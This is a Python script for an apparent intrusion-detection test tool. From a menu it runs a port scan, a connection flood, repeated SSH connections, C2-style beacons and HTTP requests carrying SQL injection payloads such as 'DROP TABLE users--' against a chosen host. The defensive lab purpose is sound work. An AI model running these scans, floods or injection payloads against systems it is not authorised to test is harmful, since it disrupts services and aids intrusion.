#!/usr/bin/env python3
"""
SENTINEL-AI Interactive Red Team Simulator
============================================
Interactive menu-based attack simulation tool.

Features:
  - Select attack type from menu
  - Configure target and parameters
  - Real-time attack execution
  - Beautiful Rich UI

⚠️  WARNING: Use ONLY in authorized lab environments!
"""

from __future__ import annotations

import asyncio
import random
import socket
import sys
import time
from pathlib import Path

_SCRIPT_DIR = Path(__file__).parent
_PROJECT_ROOT = _SCRIPT_DIR.parent.parent
sys.path.insert(0, str(_PROJECT_ROOT))

from rich.console import Console
from rich.progress import Progress, SpinnerColumn, TextColumn, TimeElapsedColumn
from rich.prompt import Prompt, IntPrompt, Confirm
from rich.table import Table
from rich.panel import Panel
from rich import box

console = Console()

_BANNER = """
[bold #ff0033]
  ██████╗ ███████╗██████╗      ████████╗███████╗ █████╗ ███╗   ███╗
  ██╔══██╗██╔════╝██╔══██╗        ██╔══╝██╔════╝██╔══██╗████╗ ████║
  ██████╔╝█████╗  ██║  ██║        ██║   █████╗  ███████║██╔████╔██║
  ██╔══██╗██╔══╝  ██║  ██║        ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║
  ██║  ██║███████╗██████╔╝        ██║   ███████╗██║  ██║██║ ╚═╝ ██║
  ╚═╝  ╚═╝╚══════╝╚═════╝         ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝
[/bold #ff0033]
[bold #ffa500]  ⚠  AUTHORIZED LAB USE ONLY — SENTINEL-AI Red Team Simulator[/bold #ffa500]
"""


# ─────────────────────────────────────────────────────────────────────────────
# Attack Simulators
# ─────────────────────────────────────────────────────────────────────────────

async def simulate_portscan(target: str, port_start: int = 1, port_end: int = 1024, delay: float = 0.005) -> int:
    """Simulate a TCP port scan."""
    hits = 0
    console.print(f"\n[bold #00ffff]🔍 PORT SCAN ATTACK[/bold #00ffff]")
    console.print(f"[#8b949e]Target: {target} | Ports: {port_start}-{port_end}[/#8b949e]\n")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task(f"Scanning {port_end - port_start + 1} ports...", total=None)

        for port in range(port_start, min(port_end + 1, port_start + 200)):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                result = sock.connect_ex((target, port))
                if result == 0:
                    hits += 1
                    console.print(f"  [#39ff14]✓ OPEN: port {port}[/#39ff14]")
                sock.close()
            except Exception:
                pass
            await asyncio.sleep(delay)

        progress.update(task, description=f"✅ Scan complete. {hits} open ports found.")

    return hits


async def simulate_bruteforce(target: str, port: int = 22, attempts: int = 100, delay: float = 0.05) -> None:
    """Simulate SSH/RDP brute force attack."""
    console.print(f"\n[bold #ffa500]🔨 BRUTE FORCE ATTACK[/bold #ffa500]")
    console.print(f"[#8b949e]Target: {target}:{port} | Attempts: {attempts}[/#8b949e]\n")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task("Brute forcing...", total=attempts)

        for i in range(attempts):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.2)
                sock.connect_ex((target, port))
                sock.close()
            except Exception:
                pass

            progress.update(task, advance=1, description=f"Attempt {i+1}/{attempts}")
            await asyncio.sleep(delay)


async def simulate_ddos(target: str, port: int = 80, packets: int = 1000, delay: float = 0.001) -> None:
    """Simulate a DDoS/DoS flood attack."""
    console.print(f"\n[bold #ff0033]💥 DDoS FLOOD ATTACK[/bold #ff0033]")
    console.print(f"[#8b949e]Target: {target}:{port} | Packets: {packets}[/#8b949e]")
    console.print("[#8b949e](Using TCP connection flood — high-volume simulation)[/#8b949e]\n")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task("Flooding...", total=packets)

        for i in range(packets):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.05)
                sock.connect_ex((target, port))
                sock.close()
            except Exception:
                pass

            progress.update(task, advance=1)
            await asyncio.sleep(delay)


async def simulate_bot_beacon(target: str, port: int = 4444, beacons: int = 20, interval: float = 5.0) -> None:
    """Simulate C2 bot beacon — periodic connections."""
    console.print(f"\n[bold #ff1493]🤖 BOT BEACON ATTACK[/bold #ff1493]")
    console.print(f"[#8b949e]Target: {target}:{port} | Beacons: {beacons} | Interval: {interval}s[/#8b949e]\n")

    for i in range(beacons):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            sock.connect_ex((target, port))
            beacon = f"BEACON|{i}|{int(time.time())}|0.0.0.0\r\n".encode()
            try:
                sock.send(beacon)
            except Exception:
                pass
            sock.close()
            console.print(f"  [#ff1493]✓ Beacon {i+1}/{beacons} sent at {time.strftime('%H:%M:%S')}[/#ff1493]")
        except Exception:
            console.print(f"  [#8b949e]✗ Beacon {i+1}/{beacons} — target unreachable[/#8b949e]")

        if i < beacons - 1:
            await asyncio.sleep(interval)


async def simulate_sqli(target: str, port: int = 80, requests: int = 50, delay: float = 0.1) -> None:
    """Simulate SQL injection HTTP requests."""
    console.print(f"\n[bold #ffff00]🌐 SQL INJECTION ATTACK[/bold #ffff00]")
    console.print(f"[#8b949e]Target: {target}:{port} | Requests: {requests}[/#8b949e]\n")

    payloads = [
        "' OR 1=1--",
        "'; DROP TABLE users--",
        "' UNION SELECT username,password FROM users--",
        "1' AND '1'='1",
        "admin'--",
        "' OR 'x'='x",
    ]

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task("Injecting...", total=requests)

        for i in range(requests):
            payload = random.choice(payloads)
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                sock.connect_ex((target, port))
                http_req = (
                    f"GET /login?user={payload}&pass=test HTTP/1.0\r\n"
                    f"Host: {target}\r\n"
                    f"User-Agent: SENTINEL-RedTeam/1.0\r\n"
                    f"\r\n"
                ).encode()
                try:
                    sock.send(http_req)
                except Exception:
                    pass
                sock.close()
            except Exception:
                pass

            progress.update(task, advance=1)
            await asyncio.sleep(delay)


# ─────────────────────────────────────────────────────────────────────────────
# Interactive Menu
# ─────────────────────────────────────────────────────────────────────────────

def show_menu() -> None:
    """Display the attack selection menu."""
    table = Table(
        title="[bold #00ffff]ATTACK SCENARIOS[/bold #00ffff]",
        box=box.ROUNDED,
        border_style="#30363d",
        header_style="bold #8b949e",
    )
    
    table.add_column("Option", style="#00ffff", justify="center", width=8)
    table.add_column("Attack Type", style="bold", width=20)
    table.add_column("Description", style="#8b949e", width=50)
    table.add_column("Severity", justify="center", width=10)
    
    table.add_row("1", "🔍 Port Scan", "Sequential port probe (1-1024)", "[#ffa500]MEDIUM[/#ffa500]")
    table.add_row("2", "🔨 Brute Force", "SSH/RDP credential attack", "[#ff4500]HIGH[/#ff4500]")
    table.add_row("3", "💥 DDoS Flood", "High-volume connection flood", "[#ff0033]CRITICAL[/#ff0033]")
    table.add_row("4", "🤖 Bot Beacon", "C2 command & control simulation", "[#ff4500]HIGH[/#ff4500]")
    table.add_row("5", "🌐 SQL Injection", "Web application attack", "[#ff4500]HIGH[/#ff4500]")
    table.add_row("6", "🎯 All Attacks", "Run all scenarios in sequence", "[#ff0033]CRITICAL[/#ff0033]")
    table.add_row("0", "❌ Exit", "Quit the simulator", "[#8b949e]---[/#8b949e]")
    
    console.print("\n")
    console.print(table)
    console.print("\n")


def get_target_config() -> dict:
    """Get target configuration from user."""
    console.print("[bold #00ffff]TARGET CONFIGURATION[/bold #00ffff]\n")
    
    # Target IP
    target = Prompt.ask(
        "[#8b949e]Enter target IP address[/#8b949e]",
        default="127.0.0.1"
    )
    
    # Authorization check
    if target not in ("127.0.0.1", "localhost", "::1"):
        console.print(
            f"\n[bold #ff0033]⚠️  WARNING: You are targeting {target}[/bold #ff0033]"
        )
        console.print("[#ffa500]Make sure you have WRITTEN AUTHORIZATION![/#ffa500]\n")
        
        if not Confirm.ask("[bold]Do you have authorization to test this host?[/bold]"):
            console.print("[#8b949e]Aborted.[/#8b949e]")
            sys.exit(0)
    
    return {"target": target}


def get_attack_params(attack_type: str) -> dict:
    """Get attack-specific parameters."""
    params = {}
    
    if attack_type == "portscan":
        console.print("\n[bold #00ffff]PORT SCAN PARAMETERS[/bold #00ffff]\n")
        params["port_start"] = IntPrompt.ask("[#8b949e]Start port[/#8b949e]", default=1)
        params["port_end"] = IntPrompt.ask("[#8b949e]End port[/#8b949e]", default=1024)
        params["delay"] = float(Prompt.ask("[#8b949e]Delay between ports (seconds)[/#8b949e]", default="0.005"))
    
    elif attack_type == "bruteforce":
        console.print("\n[bold #ffa500]BRUTE FORCE PARAMETERS[/bold #ffa500]\n")
        params["port"] = IntPrompt.ask("[#8b949e]Target port (22=SSH, 3389=RDP)[/#8b949e]", default=22)
        params["attempts"] = IntPrompt.ask("[#8b949e]Number of attempts[/#8b949e]", default=100)
        params["delay"] = float(Prompt.ask("[#8b949e]Delay between attempts (seconds)[/#8b949e]", default="0.05"))
    
    elif attack_type == "ddos":
        console.print("\n[bold #ff0033]DDoS PARAMETERS[/bold #ff0033]\n")
        params["port"] = IntPrompt.ask("[#8b949e]Target port[/#8b949e]", default=80)
        params["packets"] = IntPrompt.ask("[#8b949e]Number of packets[/#8b949e]", default=1000)
        params["delay"] = float(Prompt.ask("[#8b949e]Delay between packets (seconds)[/#8b949e]", default="0.001"))
    
    elif attack_type == "bot":
        console.print("\n[bold #ff1493]BOT BEACON PARAMETERS[/bold #ff1493]\n")
        params["port"] = IntPrompt.ask("[#8b949e]C2 port[/#8b949e]", default=4444)
        params["beacons"] = IntPrompt.ask("[#8b949e]Number of beacons[/#8b949e]", default=20)
        params["interval"] = float(Prompt.ask("[#8b949e]Interval between beacons (seconds)[/#8b949e]", default="5.0"))
    
    elif attack_type == "sqli":
        console.print("\n[bold #ffff00]SQL INJECTION PARAMETERS[/bold #ffff00]\n")
        params["port"] = IntPrompt.ask("[#8b949e]Web server port[/#8b949e]", default=80)
        params["requests"] = IntPrompt.ask("[#8b949e]Number of requests[/#8b949e]", default=50)
        params["delay"] = float(Prompt.ask("[#8b949e]Delay between requests (seconds)[/#8b949e]", default="0.1"))
    
    return params


async def run_attack(choice: str, target: str, params: dict) -> None:
    """Execute the selected attack."""
    console.print("\n" + "="*70 + "\n")
    console.print(f"[bold]Target:[/bold] [#00ffff]{target}[/#00ffff]")
    console.print(f"[bold]Started:[/bold] {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
    
    t_start = time.time()
    
    if choice == "1":
        await simulate_portscan(target, params.get("port_start", 1), params.get("port_end", 1024), params.get("delay", 0.005))
    
    elif choice == "2":
        await simulate_bruteforce(target, params.get("port", 22), params.get("attempts", 100), params.get("delay", 0.05))
    
    elif choice == "3":
        await simulate_ddos(target, params.get("port", 80), params.get("packets", 1000), params.get("delay", 0.001))
    
    elif choice == "4":
        await simulate_bot_beacon(target, params.get("port", 4444), params.get("beacons", 20), params.get("interval", 5.0))
    
    elif choice == "5":
        await simulate_sqli(target, params.get("port", 80), params.get("requests", 50), params.get("delay", 0.1))
    
    elif choice == "6":
        # Run all attacks
        await simulate_portscan(target, 1, 1024, 0.005)
        await simulate_bruteforce(target, 22, 100, 0.05)
        await simulate_ddos(target, 80, 1000, 0.001)
        await simulate_bot_beacon(target, 4444, 5, 2.0)
        await simulate_sqli(target, 80, 50, 0.1)
    
    elapsed = time.time() - t_start
    console.print(f"\n[bold #39ff14]✅ Attack simulation complete in {elapsed:.1f}s[/bold #39ff14]")
    console.print("[#8b949e]Check SENTINEL-AI dashboard for detections.[/#8b949e]\n")
    console.print("="*70 + "\n")


async def main_loop() -> None:
    """Main interactive loop."""
    console.print(_BANNER)
    
    while True:
        show_menu()
        
        choice = Prompt.ask(
            "[bold #00ffff]Select attack scenario[/bold #00ffff]",
            choices=["0", "1", "2", "3", "4", "5", "6"],
            default="1"
        )
        
        if choice == "0":
            console.print("\n[#8b949e]Exiting SENTINEL-AI Red Team Simulator.[/#8b949e]\n")
            break
        
        # Get target configuration
        config = get_target_config()
        target = config["target"]
        
        # Get attack-specific parameters
        attack_map = {
            "1": "portscan",
            "2": "bruteforce",
            "3": "ddos",
            "4": "bot",
            "5": "sqli",
            "6": "all"
        }
        
        if choice != "6":
            params = get_attack_params(attack_map[choice])
        else:
            params = {}  # Use defaults for "all"
        
        # Confirm execution
        console.print(f"\n[bold #ffa500]⚠️  Ready to launch attack against {target}[/bold #ffa500]")
        if not Confirm.ask("[bold]Proceed with attack simulation?[/bold]", default=True):
            console.print("[#8b949e]Attack cancelled.[/#8b949e]\n")
            continue
        
        # Execute attack
        await run_attack(choice, target, params)
        
        # Ask to continue
        if not Confirm.ask("\n[bold]Run another attack?[/bold]", default=True):
            console.print("\n[#8b949e]Exiting SENTINEL-AI Red Team Simulator.[/#8b949e]\n")
            break


def main() -> None:
    """Entry point."""
    try:
        asyncio.run(main_loop())
    except KeyboardInterrupt:
        console.print("\n\n[#8b949e]Interrupted by user. Exiting...[/#8b949e]\n")
    except Exception as e:
        console.print(f"\n[bold #ff0033]Error:[/bold #ff0033] {e}\n")


if __name__ == "__main__":
    main()
